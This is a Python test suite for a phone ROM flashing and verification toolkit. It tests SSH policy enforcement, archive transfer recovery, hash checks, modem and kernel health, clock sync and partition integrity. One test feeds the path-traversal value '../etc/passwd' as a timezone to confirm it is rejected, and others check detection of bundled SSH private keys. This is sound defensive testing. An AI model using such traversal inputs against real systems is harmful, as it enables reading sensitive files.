    self.assertIn('PASS: baked SSH policy',out)
    self.assertFalse(list(run.glob('post-config*.tar')))
    commands=self.commands().splitlines()
    transfers=[line for line in commands if 'tar -C / -cf - etc usr/local' in line]
    self.assertTrue(transfers)
    for line in transfers:
        self.assertIn('ServerAliveCountMax=12',line);self.assertIn('StrictHostKeyChecking=yes',line)
        self.assertIn('ForwardAgent=no',line);self.assertIn('PasswordAuthentication=no',line)
        self.assertIn('UserKnownHostsFile='+str(run/'known_hosts'),line)
    normal=[line for line in commands if line.startswith('ssh ') and line not in transfers]
    self.assertTrue(normal);self.assertTrue(all('ServerAliveCountMax=2' in line for line in normal))
    self.assertEqual(self.commands().count('flash userdata'),1)
    return out,len(transfers)
 def test_post_archive_success(self):
    out,n=self.post_archive_fixture();self.assertEqual(n,1);self.assertIn('Live readable-file heuristic findings:',out)
 def test_post_archive_recovers_timeout(self):
    out,n=self.post_archive_fixture('retry-timeout');self.assertEqual(n,2);self.assertIn('transfer failed (exit 255)',out);self.assertIn('Live readable-file heuristic findings:',out)
 def test_post_archive_recovers_missing_terminator(self):
    out,n=self.post_archive_fixture('retry-truncated');self.assertEqual(n,2);self.assertIn('tar is truncated or invalid',out);self.assertIn('Live readable-file heuristic findings:',out)
 def test_post_archive_persistent_failures(self):
    for mode,n in (('timeout',3),('truncated',3),('corrupt-tail',3),('permission',1)):
        with self.subTest(mode=mode):
            if self.log.exists():self.log.unlink()
            out,attempts=self.post_archive_fixture(mode);self.assertEqual(attempts,n)
            self.assertIn('no partial archive scanned',out);self.assertNotIn('Live readable-file heuristic findings:',out)
            self.assertIn('additional incomplete/review=1',out)
 def post_archive_cancel_fixture(self,reply,expected):
    args=self.install_args();run=args[1];childfile=self.p/'archive-pid'
    rc,out=self.interactive(args,self.install_replies()+[('MOCK archive waiting',reply)],{'MOCK_ARCHIVE_MODE':'cancel','MOCK_ARCHIVE_PID':str(childfile)},limit=60)
    self.assertEqual(rc,expected,out);self.assertIn('Cancelled',out)
    self.assertIn('Resume read-only verification',out)
    self.assertEqual(self.commands().count('tar -C / -cf - etc usr/local'),1)
    self.assertEqual(self.commands().count('flash userdata'),1)
    self.assertFalse(list(run.glob('post-config*.tar')));self.assert_lock_released()
    self.assertTrue((run/'flashed-serial').exists());self.assertNotIn('Live readable-file heuristic findings:',out)
    self.assertTrue(any('MOCK archive waiting' in f.read_text() and 'Cancelled' in f.read_text() for f in run.glob('log-*.txt')))
    self.assertTrue(childfile.exists())
    self.assertFalse((pathlib.Path('/proc')/childfile.read_text()).exists(),'archive SSH subprocess still present')
 def test_post_archive_cancel(self):
    self.post_archive_cancel_fixture('\x03',130)
 def test_post_archive_sigterm(self):
    self.post_archive_cancel_fixture(lambda pid:os.kill(pid,signal.SIGTERM),143)
 def test_post_hash_mismatch(self):
    rc,out=self.interactive(self.install_args(),self.install_replies(),{'MOCK_HASH_FAIL':'1'});self.assertEqual(rc,1,out);self.assertIn('VERDICT: FAILED',out)
 def test_post_hash_unreadable(self):
    rc,out=self.interactive(self.install_args(),self.install_replies(),{'MOCK_HASH_UNREADABLE':'1'});self.assertEqual(rc,1,out);self.assertIn('could not be read',out)
 def test_post_sudo_unavailable(self):
    rc,out=self.interactive(self.install_args(),self.install_replies(),{'MOCK_NO_SUDO':'1'});self.assertEqual(rc,2,out);self.assertNotIn('Manifest comparison passed',out)
 def assert_unbound(self,extra):
    rc,out=self.interactive(self.install_args(),self.install_replies(),extra)
    self.assertEqual(rc,2,out);self.assertIn('flashed-device binding unproven',out)
    self.assertIn('not attributed to flashed device',out);self.assertNotIn('VERDICT: FAILED',out)
    for check in ('sha256sum -c','dmesg','mmcli'):
        self.assertIn(check,self.commands())
    return out
 def test_post_wrong_serial(self):
    self.assert_unbound({'MOCK_LIVE_EVIDENCE':'dt=OTHER'})
 def test_post_missing_live_serial(self):
    self.assert_unbound({'MOCK_LIVE_EVIDENCE':''})
 def test_post_missing_bootloader_serial(self):
    self.assert_unbound({'MOCK_BOOT_SERIAL':''})
 def test_post_conflicting_serial_sources(self):
    self.assert_unbound({'MOCK_LIVE_EVIDENCE':'dt=BOOT123\ncmdline=OTHER'})
 def test_post_unbound_health_failure_not_attributed(self):
    out=self.assert_unbound({'MOCK_LIVE_EVIDENCE':'dt=OTHER','MOCK_KERNEL_FAIL':'1','MOCK_HASH_FAIL':'1'})
    self.assertIn('failure=1',out);self.assertIn('Kernel/filesystem failure reported',out)
 def test_post_legacy_record_continues_unbound(self):
    rc,out=self.interactive(self.install_args(),self.install_replies());self.assertEqual(rc,2,out)
    run=next((self.p/'state'/'minibanana-toolkit').glob('run-*'));(run/'flashed-serialno').unlink()
    rc,out=self.interactive(['post',run],self.install_replies()[3:]);self.assertEqual(rc,2,out);self.assertIn('flashed-device binding unproven',out);self.assertIn('Manifest comparison passed',out)
 def test_post_modem_failed(self):
    rc,out=self.interactive(self.install_args(),self.install_replies(),{'MOCK_MODEM_FAIL':'1'});self.assertEqual(rc,1,out);self.assertIn('FAIL: modem failed',out)
 def test_post_modem_idle(self):
    rc,out=self.interactive(self.install_args(),self.install_replies(),{'MOCK_MODEM_IDLE':'1'});self.assertEqual(rc,2,out);self.assertIn('cellular registration not established',out)
 def test_post_kernel_failure(self):
    rc,out=self.interactive(self.install_args(),self.install_replies(),{'MOCK_KERNEL_FAIL':'1'});self.assertEqual(rc,1,out);self.assertIn('Kernel/filesystem failure reported',out)
 def test_post_modem_off_and_no_ssh_patch(self):
    rc,out=self.interactive(self.install_args(),self.install_replies(),{'MOCK_MODEM_OFF':'1'})
    self.assertEqual(rc,2,out);self.assertIn('Modem intentionally OFF',out);self.assertIn('PASS: baked SSH policy',out)
    self.assertNotIn('payload=',self.commands());self.assertNotIn(' erase ',self.commands());self.assertIn('root@172.16.42.1',self.commands())
    self.assertIn('IdentitiesOnly=yes',self.commands());self.assertIn('StrictHostKeyChecking=ask',self.commands())
 def test_post_bad_baked_policy(self):
    rc,out=self.interactive(self.install_args(),self.install_replies(),{'MOCK_POLICY_FAIL':'1'})
    self.assertEqual(rc,1,out);self.assertIn('FAIL: SSH policy',out);self.assertNotIn('payload=',self.commands())
 def test_minimal_zip_and_profile(self):
    z=self.p/'minimal.zip'
    with zipfile.ZipFile(z,'w') as f:
        f.write(self.rom,'images/bananarchy-minimal-nokia-argon.img')
        f.writestr('boot-bananarchy-minimal-nokia-argon.img',b'not the userdata image')
    r=self.invoke('check',z,ri.digest(z));self.assertEqual(r.returncode,0,r.stdout)
    tar(self.p/'root.tar',{'etc/os-release':b'ID=postmarketos\nVERSION_ID=v26.06\n','usr/bin/busybox':b'not minimal'})
    r=self.invoke('check',self.rom,self.sha);self.assertEqual(r.returncode,1,r.stdout);self.assertIn('Missing Bananarchy Minimal',r.stdout)
 def test_minibanana_image_compatibility(self):
    elf=bytearray(32);elf[:6]=b'\x7fELF\x01\x01';struct.pack_into('<H',elf,18,40)
    files={'etc/os-release':b'ID=alpine\nVERSION_ID=3.24.0\nNAME="MiniBanana OS"\nPRETTY_NAME="MiniBanana OS"\n','etc/hostname':b'minibanana\n','usr/bin/busybox':bytes(elf),**{n:bytes(elf) for n in ri.MINIMAL_FILES}}
    tar(self.p/'root.tar',files)
    z=self.p/'new.zip'
    with zipfile.ZipFile(z,'w') as f:
        f.write(self.rom,'images/minibanana-os-nokia-argon.img')
        f.writestr('boot-minibanana-os-nokia-argon.img',b'diagnostic only')
    r=self.invoke('check',z,ri.digest(z));self.assertEqual(r.returncode,0,r.stdout)
    with zipfile.ZipFile(z,'a') as f:f.write(self.rom,'bananarchy-minimal-nokia-argon.img')
    r=self.invoke('check',z,ri.digest(z));self.assertEqual(r.returncode,1,r.stdout);self.assertIn('exactly one supported',r.stdout)
    files['etc/hostname']=b'not-minibanana\n';tar(self.p/'root.tar',files)
    r=self.invoke('check',self.rom,self.sha);self.assertEqual(r.returncode,1,r.stdout);self.assertIn('Missing Bananarchy Minimal',r.stdout)
 def test_ssh_fastboot_confirmation(self):
    prompts=[('SSH identity file',''),('Reboot connected Minimal phone to Fastboot?','')]
    rc,out=self.interactive(['ssh-fastboot'],prompts);self.assertEqual(rc,1,out);self.assertNotIn('/usr/local/sbin/minimal-reboot fastboot',self.commands())
    prompts[-1]=(prompts[-1][0],'y');rc,out=self.interactive(['ssh-fastboot'],prompts);self.assertEqual(rc,0,out);self.assertIn('/usr/local/sbin/minimal-reboot fastboot',self.commands())
 def clock_run(self):
    run=self.p/'state'/'minibanana-toolkit'/'run-clock';run.mkdir(parents=True)
    (run/'flashed-serial').write_text('TESTSERIAL\n');(run/'flashed-serialno').write_text('BOOT123\n');(run/'known_hosts').write_text('synthetic trusted key fixture\n')
    return run
 def test_date_time_sync(self):
    run=self.clock_run()
    for zone in ([],['Asia/Kolkata']):
        rc,out=self.interactive(['date-time',run,*zone],[('SSH identity file',''),('Synchronize phone date and time?','y')],limit=20)
        self.assertEqual(rc,0,out);self.assertIn('Clock synchronized.',out)
        if zone:self.assertIn('+0530',out)
    self.assertIn('StrictHostKeyChecking=yes',self.commands());self.assertNotIn('StrictHostKeyChecking=ask',self.commands());self.assert_no_writes();self.assert_lock_released()
 def test_date_time_refuses_unverified_target(self):
    run=self.clock_run()
    for extra in ({'MOCK_CLOCK_WRONG':'1'},{'MOCK_LIVE_EVIDENCE':'dt=OTHER'},{'MOCK_LIVE_EVIDENCE':''},{'MOCK_CLOCK_HOST_FAIL':'1'},{'MOCK_CLOCK_BACKING_FAIL':'1'}):
        self.log.unlink(missing_ok=True)
        rc,out=self.interactive(['date-time',run,'Asia/Kolkata'],[('SSH identity file','')],extra,limit=20)
        self.assertEqual(rc,1,out);self.assertNotIn('epoch=',self.commands());self.assert_lock_released()
    (run/'known_hosts').unlink();r=self.invoke('date-time',run,'Asia/Kolkata');self.assertEqual(r.returncode,1,r.stdout);self.assertIn('trusted run known_hosts required',r.stdout)
    self.assert_no_writes()
 def test_date_time_confirmation_and_failure(self):
    run=self.clock_run();args=['date-time',run,'Asia/Kolkata']
    rc,out=self.interactive(args,[('SSH identity file',''),('Synchronize phone date and time?','n')],limit=20);self.assertEqual(rc,1,out);self.assertNotIn('epoch=',self.commands())
    for extra in ({'MOCK_CLOCK_FAIL':'1'},{'MOCK_CLOCK_OFFSET':'+0000'},{'MOCK_CLOCK_SKEW':'120'}):
        rc,out=self.interactive(args,[('SSH identity file',''),('Synchronize phone date and time?','y')],extra,limit=20);self.assertEqual(rc,1,out);self.assertNotIn('Clock synchronized.',out)
    r=self.invoke('date-time',run,'../etc/passwd');self.assertEqual(r.returncode,1,r.stdout);self.assertIn('Invalid timezone name',r.stdout)
    self.assert_no_writes();self.assert_lock_released()
 def test_date_time_remote_actual_shell(self):
    script=(BASE/'minibanana-toolkit.sh').read_text().split("date_time_script(){ cat <<'SH'\n",1)[1].split('\nSH\n',1)[0]
    etc=self.p/'etc';etc.mkdir();local=etc/'localtime';local.write_bytes(b'original')
    script=script.replace('/etc/.localtime.',str(etc/'.localtime.')).replace('/etc/localtime',str(local))
    for name,body in {'id':'echo 0','date': 'case "$1" in -u) [ "$2" = -s ] && [ "$3" = @1797350000 ] || exit 97; [ "${CLOCK_FAIL:-0}" = 0 ] || exit 1; echo changed >> "$CLOCK_LOG";; *) echo "1797350000 +0530";; esac'}.items():
        f=self.bin/name;f.write_text('#!/bin/sh\n'+body+'\n');f.chmod(0o755)
    data=pathlib.Path('/usr/share/zoneinfo/Asia/Kolkata').read_bytes();log=self.p/'clock-log';prefix='epoch=1797350000; zonehash='+hashlib.sha256(data).hexdigest()+'; '
    for payload,fail in ((b'bad',0),(data+b'x',0),(data,1),(data,0)):
        r=subprocess.run(['sh','-c',prefix+script],input=payload,capture_output=True,env={**self.env,'CLOCK_LOG':str(log),'CLOCK_FAIL':str(fail)})
        if payload!=data or fail:
            self.assertNotEqual(r.returncode,0,r.stdout+r.stderr);self.assertEqual(local.read_bytes(),b'original');self.assertFalse(log.exists())
        else:
            self.assertEqual(r.returncode,0,r.stdout+r.stderr);self.assertEqual(local.read_bytes(),data);self.assertEqual(local.stat().st_mode&0o777,0o644);self.assertIn(b'CLOCK_RESULT=1797350000 +0530',r.stdout)
        self.assertFalse(list(etc.glob('.localtime.*')))
 def test_effective_ssh_policy_actual_shell(self):
    script=(BASE/'minibanana-toolkit.sh').read_text().split("ssh_policy_script(){ cat <<'SH'\n",1)[1].split('\nSH\n',1)[0]
    keydir=self.p/'keys';keydir.mkdir();(keydir/'authorized_keys').write_text('fixture public key\n')
    script=script.replace('/root/.ssh',str(keydir))
    fixtures={
        'id':'echo 0',
        'ip':'echo "2: usb0 inet 172.16.42.1/24"',
        'stat':'case "$*" in *authorized_keys) echo 0:600;; *) echo 0:700;; esac',
        'sshd':"""[ "$1" != -t ] || exit 0
[ "${POLICY_READ_FAIL:-0}" = 0 ] || exit 1
if [ "${POLICY_CAPITALIZED:-0}" = 1 ]; then
 printf '%s\\n' "PasswordAuthentication ${PASSWORD_POLICY:-no}" 'KbdInteractiveAuthentication no' 'PubkeyAuthentication yes' "AllowUsers ${ALLOW_USER:-root}" 'DisableForwarding yes'
 case "$*" in *addr=172.16.42.2,laddr=172.16.42.1*) echo "PermitRootLogin ${USB_POLICY:-prohibit-password}";; *) echo "PermitRootLogin ${OUTSIDE_POLICY:-no}";; esac
else
 printf '%s\\n' "passwordauthentication ${PASSWORD_POLICY:-no}" 'kbdinteractiveauthentication no' 'pubkeyauthentication yes' "allowusers ${ALLOW_USER:-root}" 'disableforwarding yes'
 case "$*" in *addr=172.16.42.2,laddr=172.16.42.1*) echo "permitrootlogin ${USB_POLICY:-prohibit-password}";; *) echo "permitrootlogin ${OUTSIDE_POLICY:-no}";; esac
fi""",
    }
    for name,body in fixtures.items():
        f=self.bin/name;f.write_text('#!/bin/sh\n'+body+'\n');f.chmod(0o755)
    env={**self.env,'SSH_CONNECTION':'172.16.42.2 40000 172.16.42.1 22'}
    for capitalized in ('0','1'):
        for extra,rc in (({},0),({'PASSWORD_POLICY':'yes'},1),({'OUTSIDE_POLICY':'yes'},1),({'USB_POLICY':'yes'},1),({'ALLOW_USER':'ROOT'},1),({'POLICY_READ_FAIL':'1'},2),({'SSH_CONNECTION':'192.168.1.2 40000 192.168.1.1 22'},2)):
            with self.subTest(capitalized=capitalized,extra=extra):
                result=subprocess.run(['sh','-c',script],env={**env,'POLICY_CAPITALIZED':capitalized,**extra},capture_output=True,text=True)
                self.assertEqual(result.returncode,rc,result.stdout+result.stderr)
 def test_noncompact_partition_tamper(self):
    w=self.p/'parts';w.mkdir()
    from unittest.mock import patch
    with patch.dict(os.environ,self.env): ri.split(self.rom,w)
    with self.rom.open('r+b') as f:f.seek(2048*512+4096);f.write(b'changed')
    with self.assertRaisesRegex(ValueError,'Inspected partition mismatch'):ri.verify_partitions(self.rom,w)
 def test_startup_inventory(self):
    import post_review as pr
    baseline=self.p/'baseline'; live=self.p/'live'; baseline.write_text('/etc/ssh/ssh_config\n/usr/local/bin/test\n')
    live.write_text(baseline.read_text());self.assertEqual(pr.inventory(baseline,live),0)
    live.write_text(baseline.read_text()+'/etc/init.d/new\n');self.assertEqual(pr.inventory(baseline,live),2)
    keys=''.join('/etc/ssh/ssh_host_'+k+'_key'+suffix+'\n' for k in ('ed25519','ecdsa','rsa','mldsa44_ed25519') for suffix in ('','.pub'))
    live.write_text(baseline.read_text()+keys);self.assertEqual(pr.inventory(baseline,live),0)
    live.write_text(baseline.read_text()+keys+'/etc/ssh/ssh_host_custom_key\n');self.assertEqual(pr.inventory(baseline,live),2)
    live.write_text(baseline.read_text()+keys+'/usr/local/ssh_host_ed25519_key\n');self.assertEqual(pr.inventory(baseline,live),2)
    baseline.write_text(baseline.read_text()+'/etc/ssh/ssh_host_rsa_key\n')
    live.write_text('/etc/ssh/ssh_config\n/usr/local/bin/test\n'+keys.replace('/etc/ssh/ssh_host_rsa_key\n',''));self.assertEqual(pr.inventory(baseline,live),2)
 def test_quoted_hash_reports(self):
    import post_review as pr
    manifest=self.p/'manifest';report=self.p/'report'
    paths=['/usr/bin/test','/usr/share/ModemManager/fcc-unlock.available.d/8086:7360','/usr/share/ModemManager/modem-setup.available.d/0000:0000','/usr/share/ModemManager/fcc-unlock.available.d/8086:7560','/usr/share/ModemManager/fcc-unlock.available.d/14c0:4d75',"/usr/share/with 'quote' and space"]
    manifest.write_text(''.join('0'*64+'  '+p+'\n' for p in paths))
    lines=[paths[0]]+["'"+p+"'" for p in paths[1:-1]]+['"'+paths[-1]+'"']
    good=''.join(line+': OK\n' for line in lines)
    for text,rc in ((good,0),(''.join(p+': OK\n' for p in paths),0), (good+lines[1]+': FAILED\n',1), (good+lines[1]+': FAILED open or read\n',1), (good.replace(lines[1]+': OK\n',''),2), (good.replace(lines[1]+': OK',lines[1]+" '/extra': OK"),2), (good.replace(lines[1]+': OK',lines[1][:-1]+': OK'),2), (good.replace(lines[1]+': OK',lines[2]+': OK'),2)):
        report.write_text(text);self.assertEqual(pr.hashes(manifest,report),rc,text)
 def test_live_host_key_classification(self):
    archive=self.p/'hostkeys.tar'
    names=['etc/ssh/ssh_host_'+k+'_key' for k in ('ed25519','ecdsa','rsa','mldsa44_ed25519')]
    def write(entries):
        with tarfile.open(archive,'w') as t:
            for name,mode,uid in entries:
                data=b'synthetic key fixture, not a credential'; info=tarfile.TarInfo(name);info.mode=mode;info.uid=uid;info.gid=0;info.size=len(data);t.addfile(info,io.BytesIO(data))
    write([(n,0o600,0) for n in names])
    findings=[];ri.scan_archive(archive,'root',[],{},findings)
    self.assertEqual(len([f for f in findings if 'bundled private-key' in f]),4)
    findings=[];ri.scan_archive(archive,'root',[],{},findings,live_startup=set())
    self.assertEqual(findings,[])
    findings=[];ri.scan_archive(archive,'root',[],{},findings,live_startup={'/'+names[0]})
    self.assertEqual(len(findings),1);self.assertIn(names[0],findings[0])
    write([(names[0],0o644,0),(names[1],0o600,1000),('etc/ssh/ssh_host_custom_key',0o600,0)])
    findings=[];ri.scan_archive(archive,'root',[],{},findings,live_startup=set())
    self.assertEqual(len(findings),3);self.assertTrue(all('private-key path' in f for f in findings))
    baseline=self.p/'baseline';baseline.write_text('/etc/ssh/sshd_config\n')
    r=subprocess.run([sys.executable,str(BASE/'rom_inspect.py'),'scan-live',str(archive),'--startup-baseline',str(baseline)],capture_output=True,text=True)
    self.assertEqual(r.returncode,2,r.stdout+r.stderr)
 def test_remote_backing_actual_shell(self):
    # Extract the exact shipped snippet, not a duplicate implementation.
    script=(BASE/'minibanana-toolkit.sh').read_text().split("backing_script(){ cat <<'SH'\n",1)[1].split('\nSH\n',1)[0]
    mount=self.p/'mountinfo'; block=self.p/'block'; (block/'loop0/loop').mkdir(parents=True)
    back=block/'loop0/loop/backing_file';back.write_text('/dev/mmcblk0p39\n')
    mount.write_text('1 0 7:2 / / rw - ext4 /dev/loop0p2 rw\n2 1 7:1 / /boot rw - ext4 /dev/loop0p1 rw\n')
    def check():return subprocess.run(['sh','-c',script,'fixture',str(mount),str(block)],capture_output=True,text=True)
    self.assertEqual(check().returncode,0,check().stdout)
    back.write_text('/dev/mmcblk1p1\n');self.assertNotEqual(check().returncode,0)
    back.write_text('/dev/mmcblk0p39\n');mount.write_text(mount.read_text().replace('/dev/loop0p1','/dev/loop0p2'));self.assertNotEqual(check().returncode,0)
 def test_remote_health_actual_shell(self):
    script=(BASE/'minibanana-toolkit.sh').read_text().split("kernel_script(){ cat <<'SH'\n",1)[1].split('\nSH\n',1)[0]
    d=self.bin/'dmesg';d.write_text('#!/bin/sh\nprintf "%s\\n" "$DMESG_FIXTURE"\n');d.chmod(0o755)
    for text,rc in [('normal boot',0),('modem crashed',2),('Oops: kernel failure',1)]:
        r=subprocess.run(['sh','-c',script],env={**self.env,'DMESG_FIXTURE':text},capture_output=True,text=True);self.assertEqual(r.returncode,rc,r.stdout+r.stderr)
 def test_privileged_wrapper_actual_shell(self):
    # Load the exact shipped functions without invoking main. The remote shim
    # syntax-checks and executes the exact outer command under POSIX sh.
    toolkit=BASE/'minibanana-toolkit.sh'
    driver=r"""
source <(sed '$d' "$0")
remote(){
    [ "$#" = 1 ] || return 99
    sh -n -c "$1" || return 98
    sh -c "$1"
}
privileged "$(kernel_script)"
"""
    for name,body in {
        'id':'printf "%s\\n" "$FIXTURE_UID"',
        'sudo':'[ "$1" = -n ] || exit 97; shift; [ "$1" = sh ] || exit 96; exec "$@"',
        'dmesg':'printf "%s\\n" "$DMESG_FIXTURE"',
    }.items():
        p=self.bin/name;p.write_text('#!/bin/sh\n'+body+'\n');p.chmod(0o755)
    for uid in ('0','1000'):
        for text,rc,marker in [('normal boot',0,'BANANARCHY_KERNEL_STATUS=0'),('Oops: kernel failure',1,'BANANARCHY_KERNEL_STATUS=1'),('modem fatal crash',2,'REVIEW: kernel error patterns found')]:
            with self.subTest(uid=uid,text=text):
                r=subprocess.run(['bash','-c',driver,str(toolkit)],env={**self.env,'FIXTURE_UID':uid,'DMESG_FIXTURE':text},capture_output=True,text=True,timeout=10)
                self.assertEqual(r.returncode,rc,r.stdout+r.stderr);self.assertIn(marker,r.stdout)
    # Arbitrary quote-bearing fixed payload must survive byte-for-byte semantics.
    driver=driver.replace('privileged "$(kernel_script)"', 'privileged "$1"')
    payload="printf '%s\\n' \"it's a literal apostrophe\""
    r=subprocess.run(['bash','-c',driver,str(toolkit),payload],env={**self.env,'FIXTURE_UID':'1000'},capture_output=True,text=True,timeout=10)
    self.assertEqual(r.returncode,0,r.stderr);self.assertEqual(r.stdout,"it's a literal apostrophe\n")
 def test_remote_modem_actual_shell(self):
    script=(BASE/'minibanana-toolkit.sh').read_text().split("modem_script(){ cat <<'SH'\n",1)[1].split('\nSH\n',1)[0]
    proc=self.p/'remoteproc'; modem=proc/'remoteproc0';modem.mkdir(parents=True);(modem/'name').write_text('4080000.remoteproc\n');(modem/'state').write_text('running\n')
    helper=self.bin/'minimal-modem';helper.write_text('#!/bin/sh\necho "${MODEM_POWER:-ON}"\n');helper.chmod(0o755)
    mm=self.bin/'mmcli';mm.write_text("""#!/bin/sh
if [ "$1" = -i ]; then exit 0; fi
printf '%s\n' "modem.generic.state : $MODEM_STATE" "modem.3gpp.registration-state : $REG_STATE" "modem.generic.sim : /org/freedesktop/ModemManager1/SIM/0" "modem.generic.unlock-required : none"
""");mm.chmod(0o755)
    r=subprocess.run(['sh','-c',script,'fixture',str(proc)],env={**self.env,'MODEM_POWER':'OFF'},capture_output=True,text=True);self.assertEqual(r.returncode,0,r.stdout);self.assertIn('intentionally OFF',r.stdout)
    for state,reg,rc in [('registered','home',0),('enabled','idle',2),('failed','unknown',1)]:
        r=subprocess.run(['sh','-c',script,'fixture',str(proc)],env={**self.env,'MODEM_STATE':state,'REG_STATE':reg},capture_output=True,text=True);self.assertEqual(r.returncode,rc,r.stdout+r.stderr)
    (modem/'state').write_text('crashed\n');r=subprocess.run(['sh','-c',script,'fixture',str(proc)],env={**self.env,'MODEM_STATE':'registered','REG_STATE':'home'},capture_output=True,text=True);self.assertEqual(r.returncode,1,r.stdout+r.stderr)
 def test_resize_changed_tree_rejected(self):
    large=self.p/'large.img';image(large,300);work=self.p/'resize';work.mkdir();bad=self.p/'bad.tar';tar(bad,{'etc/init.d/changed':b'changed'})
    r=subprocess.run([sys.executable,str(BASE/'rom_inspect.py'),'prepare',str(large),str(work),str(304*M),ri.digest(large)],env={**self.env,'MOCK_FORCE':'1','MOCK_BAD_TREE':str(bad)},capture_output=True,text=True,timeout=180)
    self.assertNotEqual(r.returncode,0,r.stdout);self.assertIn('Filesystem tree content/metadata changed',r.stdout);self.assertFalse((work/'flash-path').exists())
 def test_mock_resize_and_content_check(self):
    large=self.p/'large.img'; image(large,300); original=ri.digest(large); work=self.p/'resize';work.mkdir()
    r=subprocess.run([sys.executable,str(BASE/'rom_inspect.py'),'prepare',str(large),str(work),str(305*M),original],env={**self.env,'MOCK_FORCE':'1'},stdout=subprocess.PIPE,stderr=subprocess.STDOUT,text=True,timeout=180)
    # 305 MiB includes 5 MiB boot/padding and 32 MiB slack; target root is 268 MiB; input is 305 MiB exactly, so force a smaller cap instead below.
    self.assertEqual(r.returncode,0,r.stdout)
    work2=self.p/'resize2';work2.mkdir()
    r=subprocess.run([sys.executable,str(BASE/'rom_inspect.py'),'prepare',str(large),str(work2),str(304*M),original],env={**self.env,'MOCK_FORCE':'1'},stdout=subprocess.PIPE,stderr=subprocess.STDOUT,text=True,timeout=180)
    self.assertEqual(r.returncode,0,r.stdout); self.assertIn('tree comparison passed',r.stdout);self.assertIn('retrying forced resize',r.stdout);self.assertLessEqual((work2/'compact.img').stat().st_size,304*M);self.assertEqual(ri.digest(large),original)

class ArchiveTreeTests(unittest.TestCase):
 def setUp(self):
    self.t=tempfile.TemporaryDirectory(); self.addCleanup(self.t.cleanup); self.p=pathlib.Path(self.t.name)
 def archive(self,name,entries):
    path=self.p/name
    with tarfile.open(path,'w') as t:
        for member,kind,value,mode,uid,gid in entries:
            info=tarfile.TarInfo(member); info.mode=mode; info.uid=uid; info.gid=gid
            if kind==tarfile.REGTYPE:
                info.size=len(value); t.addfile(info,io.BytesIO(value))
            else:
                info.type=kind; info.linkname=value; t.addfile(info)
    return path
 def pair(self,reverse=False,data=b'gawk binary',mode=0o755,uid=0,gid=0):
    a,b='./usr/bin/gawk','./usr/bin/gawk-5.3.2'
    if reverse: a,b=b,a
    return [(a,tarfile.REGTYPE,data,mode,uid,gid),(b,tarfile.LNKTYPE,a,mode,uid,gid)]
 def test_reversed_hardlink_anchor(self):
    a=self.archive('a.tar',self.pair()); b=self.archive('b.tar',self.pair(True))
    self.assertEqual(ri.archive_tree(a),ri.archive_tree(b))
 def test_hardlink_content_and_metadata_changes(self):
    expected=ri.archive_tree(self.archive('a.tar',self.pair()))
    for change in ({'data':b'changed'}, {'mode':0o777}, {'uid':1000}, {'gid':1000}):
        with self.subTest(change=change):
            self.assertNotEqual(expected,ri.archive_tree(self.archive('b.tar',self.pair(True,**change))))
    changed=self.pair(True); n,k,v,m,u,g=changed[1]; changed[1]=(n,k,v,0o777,u,g)
    self.assertNotEqual(expected,ri.archive_tree(self.archive('b.tar',changed)))
 def test_hardlink_relationship_changes(self):
    a,b=self.pair(); third=('./usr/bin/other',tarfile.REGTYPE,a[2],a[3],a[4],a[5])
    expected=ri.archive_tree(self.archive('a.tar',[a,b,third]))
    independent=(b[0],tarfile.REGTYPE,a[2],b[3],b[4],b[5])
    reassigned=(b[0],tarfile.LNKTYPE,third[0],b[3],b[4],b[5])
    for entries in ([a,independent,third],[a,reassigned,third],[a,third]):
        self.assertNotEqual(expected,ri.archive_tree(self.archive('b.tar',entries)))
 def test_hardlink_chains_and_order(self):
    a,b=self.pair(); c=('./usr/bin/third',tarfile.LNKTYPE,b[0],b[3],b[4],b[5])
    direct=(c[0],c[1],a[0],c[3],c[4],c[5])
    self.assertEqual(ri.archive_tree(self.archive('a.tar',[a,b,direct])),ri.archive_tree(self.archive('b.tar',[c,b,a])))
 def test_malformed_hardlinks_rejected(self):
    a,b=self.pair(); cycle=(a[0],tarfile.LNKTYPE,b[0],a[3],a[4],a[5])
    for entries in ([b],[cycle,b],[(a[0],tarfile.SYMTYPE,'elsewhere',a[3],a[4],a[5]),b],[(a[0],tarfile.DIRTYPE,'',a[3],a[4],a[5]),b]):
        with self.subTest(entries=entries),self.assertRaisesRegex(ValueError,'tar hardlink'):
            ri.archive_tree(self.archive('bad.tar',entries))
 def test_symlink_targets_and_types_still_checked(self):
    a,b=self.pair(); link=('sym',tarfile.SYMTYPE,'usr/bin/gawk',0o777,0,0)
    expected=ri.archive_tree(self.archive('a.tar',[a,b,link]))
    for entry in [('sym',tarfile.SYMTYPE,'elsewhere',0o777,0,0),('sym',tarfile.REGTYPE,b'usr/bin/gawk',0o777,0,0)]:
        self.assertNotEqual(expected,ri.archive_tree(self.archive('b.tar',[a,b,entry])))

class RealFilesystemTests(unittest.TestCase):
 @unittest.skipUnless(all(shutil.which(x) for x in ('mkfs.ext4','e2fsck','resize2fs','guestfish')), 'real e2fsprogs/libguestfs unavailable')
 def test_real_resize_and_partition_bytes(self):
    # No device access: real ext4 files and real appliance, disposable working directory.
    with tempfile.TemporaryDirectory() as tmp:
        p=pathlib.Path(tmp); img=p/'real.img'; image(img,300)
        parts=ri.layout(img)
        for (start,count),label,dirname in zip(parts,('pmOS_boot','pmOS_root'),('boot-src','root-src')):
            fs=p/(label+'.fs'); fs.touch(); os.truncate(fs,count*512)
            source=p/dirname; source.mkdir(); (source/'marker').write_bytes(b'preserve me\n')
            subprocess.run(['mkfs.ext4','-F','-q','-L',label,'-d',str(source),str(fs)],check=True)
            with img.open('r+b') as out,fs.open('rb') as f:out.seek(start*512);ri.copy_n(f,out,count*512)
        before=ri.digest(img); work=p/'work';work.mkdir()
        result=ri.compact(img,work,304*M)
        self.assertEqual(result.name,'compact.img');self.assertLessEqual(result.stat().st_size,304*M)
        ri.verify_partitions(result,work);self.assertEqual(ri.digest(img),before)
        # The real shrink routine also checks the full exported tree before/after.

if __name__=='__main__':
 if os.geteuid()==0:sys.exit('Run tests as an ordinary user (the toolkit refuses root).')
 unittest.main(verbosity=2)
